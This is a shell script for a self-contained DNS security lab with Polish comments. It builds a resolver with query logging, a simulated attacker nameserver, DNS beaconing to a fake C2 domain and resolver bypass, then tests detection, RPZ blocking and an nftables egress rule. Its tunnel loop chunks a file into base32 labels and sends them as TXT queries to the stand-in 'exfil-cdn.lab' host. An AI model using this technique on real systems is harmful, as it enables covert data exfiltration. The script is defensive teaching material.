#!/bin/sh
# Lab 20/04: zagrożenia DNS — resolver unbound z logowaniem zapytań i RPZ, tunel DNS do serwera napastnika,
# wykrywanie po długości/entropii nazw, blokada DNS z pominięciem resolvera. Kontener alpine --privileged.
# Przestrzenie nazw: res (resolver 10.30.0.53), cli (klient 10.30.0.10), atk (NS napastnika 10.30.0.66).
out() { printf '%s\t%s\n' "$1" "$(printf '%s' "$2" | base64 -w0)"; }
apk add -q iproute2 unbound bind-tools nftables python3 coreutils >/dev/null 2>&1
mkdir -p /w && for f in authns.py detect.py; do sed 's/\r$//' /lab/$f > /w/$f; done
ip link add br0 type bridge; ip link set br0 up
for n in res cli atk; do
  ip netns add $n; ip link add v-$n type veth peer name eth0 netns $n
  ip link set v-$n master br0; ip link set v-$n up; ip -n $n link set eth0 up; ip -n $n link set lo up
done
ip -n res addr add 10.30.0.53/24 dev eth0; ip -n cli addr add 10.30.0.10/24 dev eth0; ip -n atk addr add 10.30.0.66/24 dev eth0
ip netns exec atk python3 /w/authns.py 10.30.0.66 /tmp/atk.log &

conf() { # $1 = with_rpz
cat > /tmp/unbound.conf <<EOF
server:
  interface: 10.30.0.53
  access-control: 10.30.0.0/24 allow
  username: ""
  chroot: ""
  directory: "/tmp"
  pidfile: "/tmp/unbound.pid"
  logfile: "/tmp/unbound.log"
  use-syslog: no
  verbosity: 1
  log-queries: yes
  log-local-actions: yes
  qname-minimisation: no
  do-not-query-localhost: no
  module-config: "respip iterator"
  local-zone: "corp.lab." static
  local-data: "app.corp.lab. A 10.30.0.80"
  local-data: "git.corp.lab. A 10.30.0.81"
  local-data: "db.corp.lab. A 10.30.0.82"
  local-data: "repo.corp.lab. A 10.30.0.83"
stub-zone:
  name: "exfil-cdn.lab"
  stub-addr: 10.30.0.66
stub-zone:
  name: "malware-c2.lab"
  stub-addr: 10.30.0.66
EOF
if [ "$1" = rpz ]; then
cat >> /tmp/unbound.conf <<EOF
rpz:
  name: "rpz.lab."
  zonefile: "/tmp/rpz.zone"
  rpz-log: yes
  rpz-log-name: "lab-rpz"
EOF
cat > /tmp/rpz.zone <<EOF
\$ORIGIN rpz.lab.
\$TTL 60
@ IN SOA localhost. admin.localhost. 1 3600 600 86400 60
@ IN NS localhost.
exfil-cdn.lab CNAME .
*.exfil-cdn.lab CNAME .
malware-c2.lab CNAME .
*.malware-c2.lab CNAME .
EOF
fi
}
start_unbound() { [ -f /tmp/unbound.pid ] && kill $(cat /tmp/unbound.pid) 2>/dev/null; sleep 1; ip netns exec res unbound -c /tmp/unbound.conf; sleep 1; }
Q() { ip netns exec cli dig +short +tries=1 +time=2 "$@" 2>&1; }

round() { # $1 = tag
  : > /tmp/atk.log
  # ruch legalny
  for i in $(seq 1 40); do for h in app git db repo; do Q @10.30.0.53 $h.corp.lab A >/dev/null; done; done
  # C2: kilka zapytań do domeny złośliwej
  for i in 1 2 3 4 5; do Q @10.30.0.53 beacon$i.malware-c2.lab A >/dev/null; done
  # tunel DNS: 3600 B „pliku” w kawałkach po 30 B (base32) jako TXT
  head -c 3600 /dev/urandom > /tmp/secret.bin
  split -b 30 -d -a 3 /tmp/secret.bin /tmp/chunk_
  n=0; for c in /tmp/chunk_*; do
    lbl=$(base32 -w0 "$c" | tr -d '=' | tr 'A-Z' 'a-z')
    R=$(Q @10.30.0.53 "$lbl.$n.exfil-cdn.lab" TXT); n=$((n+1))
  done
  rm -f /tmp/chunk_*
  out "LAST_ANSWER_$1" "$R"
  out "ATK_RECV_$1" "$(grep -c exfil-cdn /tmp/atk.log) $(grep -c malware-c2 /tmp/atk.log)"
  out "C2_ANSWER_$1" "$(ip netns exec cli dig +tries=1 +time=2 beacon1.malware-c2.lab A @10.30.0.53 | grep -E 'status:|ANSWER SECTION' | head -2)"
}

# ---------------- runda 1: resolver z logowaniem, bez RPZ ----------------
conf none; start_unbound
round NORPZ
out DETECT_NORPZ "$(python3 /w/detect.py /tmp/unbound.log)"
out LOG_SAMPLE "$(grep -E 'info: 10.30.0.10 ' /tmp/unbound.log | grep -E 'corp.lab|exfil' | sed -n '1p;200p;201p')"
# ---------------- runda 2: RPZ blokuje domeny napastnika ----------------
mv /tmp/unbound.log /tmp/unbound.norpz.log
conf rpz; start_unbound
round RPZ
out RPZ_HITS "$(grep -c 'rpz: applied' /tmp/unbound.log)"
out RPZ_SAMPLE "$(grep 'rpz: applied' /tmp/unbound.log | head -2)"
# ---------------- runda 3: ominięcie resolvera i blokada egress DNS ----------------
: > /tmp/atk.log
out BYPASS_OPEN "$(Q @10.30.0.66 test1.exfil-cdn.lab TXT)"
ip netns exec cli nft -f - <<'EOF'
table inet egress {
  chain out {
    type filter hook output priority 0; policy accept;
    ip daddr 10.30.0.53 udp dport 53 accept
    ip daddr 10.30.0.53 tcp dport 53 accept
    udp dport { 53, 853 } counter drop
    tcp dport { 53, 853 } counter drop
  }
}
EOF
out BYPASS_BLOCKED "$(Q @10.30.0.66 test2.exfil-cdn.lab TXT)"
out RESOLVER_STILL "$(Q @10.30.0.53 app.corp.lab A)"
out ATK_BYPASS "$(cat /tmp/atk.log)"
out NFT "$(ip netns exec cli nft list ruleset | grep -E 'counter')"
echo DONE
